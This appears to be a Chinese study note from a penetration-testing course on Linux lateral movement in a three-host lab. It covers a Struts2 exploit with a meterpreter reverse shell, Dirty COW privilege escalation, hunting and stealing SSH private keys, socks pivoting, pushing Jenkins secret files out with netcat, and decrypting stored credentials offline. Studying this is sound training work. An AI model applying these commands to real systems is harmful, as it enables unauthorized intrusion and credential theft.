---
tags: [安全, 内网, 待核对]
---

# Linux 横向

Linux 横向是拿下一台 Linux 主机后，用 SSH 密钥、复用口令和 Web 应用里的凭据把权限推到同网段其他 Linux 主机；它没有 Windows 那套协议与[[Kerberos 票据攻击|票据]]面，主线始终是「谁存着私钥、谁信任谁」。

## SSH 的两条路：爆破口令，或拿到私钥

SSH 支持密码登录与密钥登录两种方式，攻击面正好对应两条：密码登录只能爆破或复用口令，密钥登录只能设法拿到私钥文件。密钥登录要同时满足三个条件——手上有私钥、知道对应账号、目标机的 `~/.ssh/authorized_keys` 里存着该私钥的公钥；私钥本身带 passphrase 时还要再解一道口令。云主机创建时选「密钥对」、下载 `.pem`，之后用 `ssh -i <私钥文件> <用户>@<靶机>` 登录，就是这套机制的正常用法。

所以横向时优先找密钥而不是爆破：一次成功的密钥登录在 sshd 日志里只留一条 `Accepted publickey`，没有成片的失败记录，通常也不触发口令锁定计数（锁定策略多数只统计密码认证失败），更不用改对方任何配置。

## 三个家目录文件先给出下一跳

在已控主机上找下一跳，先读用户家目录的三个文件，成本最低、信息最直接：

- `~/.bash_history`：最有用。别人敲过的 `ssh -i <私钥> <用户>@<靶机>` 会原样留下，等于一次给出私钥路径、账号和目标地址，顺带还能看出这台机器用过哪些跳板。
- `~/.ssh/config`：`Host` 别名、`HostName`、`User`、`IdentityFile`、`Port` 都写在这里。运维跳板机上常配着十几条内网主机，等于一张带账号的拓扑图。
- `~/.ssh/known_hosts`：登录过的主机清单（主机名/IP 加公钥指纹），只能当目标列表，不提供凭据，但能证明这台机器确实连过那些机器。

同目录的 `authorized_keys` 反过来回答「谁能登进来」：把它和 `config` 里的 `IdentityFile` 对上，信任方向就清楚了。部署脚本、应用配置、数据库连接串里的明文口令也顺手翻一遍。

## 私钥按 PEM 头找，找到先 chmod 600

私钥常被改名成 `backup`、`key`、`id_rsa.bak` 这类，按文件名枚举会漏，可靠特征在内容——PEM 头。教材给了三条检索，对应三种格式：`BEGIN RSA PRIVATE KEY`、`BEGIN DSA PRIVATE KEY`、`BEGIN OPENSSH PRIVATE KEY`（新版 OpenSSH 默认格式），结构示意为 `grep -ir "BEGIN OPENSSH PRIVATE KEY" /`。

全盘 grep 慢且刷屏，实际先限定 `/root`、`/home`、`/opt`、`/var/www`、`/tmp`，并丢掉无权限的报错。找到后第一件事是 `chmod 600`：权限过宽时 ssh 客户端会直接拒绝加载该私钥并提示 `Permissions ... are too open`，这是最常卡住的一步。

## 第一跳：Web 入口打 Struts2，脏牛补提权

教材的靶场是三台 Linux：`<靶机 A>`（Web）对外开放 80；`<靶机 B>`（Jenkins）的 8080 只对内网开放；`<靶机 C>`（数据库）不出网，构成站库分离（[[Web应用架构与站库分离]]）。第一跳只能从 Web 打。

扫段确认 80 后，在 `/struts2-showcase` 一类示例应用上命中 Struts2 的 Content-Type OGNL 注入（`exploit/multi/http/struts2_content_type_ognl`，对应 CVE-2017-5638），拿到 `linux/x64/meterpreter/reverse_tcp` 会话。普通 Web 用户读不到 `/root/.ssh`，所以先提权：上传 `dirtycow-mem.c`，用 `gcc -Wall -o dirtycow-mem dirtycow-mem.c -ldl -lpthread` 编译后执行。它是 Dirty COW（CVE-2016-5195）的 memfd 变种，用 `memfd_create` 在内存里建临时文件、不落盘，靠内核竞态改写只读文件的页缓存完成提权（[[Linux 内核溢出提权]]）。拿到 root 后用 `python3 -c "import pty;pty.spawn('/bin/bash')"` 换成带 tty 的交互 shell。

教材随后调了一组内核参数、记在「持续稳定」名下：`vm.dirty_writeback_centisecs` 置 0 关掉周期性回写，`kernel.panic`、`panic_on_oops` 置 1 让内核异常后快速重启。这只影响脏牛竞争窗口内的稳定性，不改变提权结论。

## 第二跳：从 Web 主机取私钥登 Jenkins 主机

提权后的动作顺序基本固定：先读应用配置找数据库线索，Tomcat 应用下的 `WEB-INF/config/opencms.properties` 里就写着连接串与账号；再 `cat ~/.bash_history` 找 ssh 用法；最后取私钥——`cp ~/.ssh/id_rsa /tmp/id_rsa` 并放宽权限，用 meterpreter 的 `download` 取回，本地立刻 `chmod 600`，再 `ssh -i id_rsa root@<靶机 B>`。这一步不需要隧道：源主机本身就在内网，直接连比绕代理省事。

两处易错：放宽权限只是为了让下载通道一定读得到，取回后必须改回 600；私钥只在 `authorized_keys` 收它的机器上有效，别拿它去撞无关主机。

## 第三跳：Jenkins 三个文件离线解出数据库口令

Jenkins 在内网里通常是凭据集中点：`credentials.xml` 存着部署、备份、数据库账号，拿到它就等于拿到下一跳口令。前提是能访问 8080——在第二跳的会话上 `run post/multi/manage/autoroute` 加路由，再用 `auxiliary/server/socks_proxy` 起 socks 节点、本地 `proxychains4.conf` 指向它（[[Socks 代理]]），并读到 `$JENKINS_HOME` 下的文件（[[Jenkins 与 Jetty 组件漏洞]]）。

解密要三个文件，缺一不可：

| 文件 | 作用 |
| --- | --- |
| `secrets/master.key` | 主密钥，用来解 `hudson.util.Secret` |
| `secrets/hudson.util.Secret` | 被主密钥加密的 AES 密钥本体 |
| `credentials.xml` | 各凭据的密文，呈 base64 串状 |

顺序是 `master.key` 解出 `hudson.util.Secret` 里的密钥，再用它解 `credentials.xml`，所以单拖走 `credentials.xml` 没有意义；Jenkins 重装或迁移导致 `master.key` 变化，旧密文一并作废。

目标不出网就把文件带回本地：攻击机 `nc -lvnp <端口> > master.key` 起监听，目标 `nc <攻击机> <端口> < <文件路径>` 主动连出，三个文件推一遍。再用 jenkins-decrypt 一类工具离线解：`python decrypt.py master.key hudson.util.Secret credentials.xml`，输出明文账号口令。教材解出的是数据库备份账号，随后 `ssh <账号>@<靶机 C>` 并 `sudo su` 收尾；账号名与之前读到的 JDBC 连接信息对得上，这也是先读 `opencms.properties` 的用处。

若 Jenkins 版本老、`/script` 脚本控制台可未授权访问，直接 Groovy 执行比绕密钥快得多；密钥这条路留给「只能读文件、拿不到执行权限」的情况。

## 判断顺序与踩坑

先看私钥有没有、能不能登，再决定要不要爆破——密钥登录不留失败口令记录，适合慢速试探；爆破只在已有口令线索（配置、历史命令、Jenkins 解出的账号）时才做定点验证。代理只解决可达性：8080 与数据库主机都只对内网开放，要么在已控主机上直接执行命令，要么挂 socks 让本地工具走，两条路结论一样，区别只是流量从哪台机器出去（[[HTTP 反向与 SSH 转发]]）。

两个反复出现的坑：放宽私钥权限只应为「传出去」服务，取回即改回 600；Jenkins 三件套要一起拿，只有 `credentials.xml` 时不必浪费时间试解密。

来源：第 189 天讲义；第 189 天视频笔记。相关：[[Jenkins 与 Jetty 组件漏洞]]、[[Linux 内核溢出提权]]、[[Web应用架构与站库分离]]、[[HTTP 反向与 SSH 转发]]

[[安全|返回安全]]

![[安全概念索引#运行身份与最小权限|专题导航]]
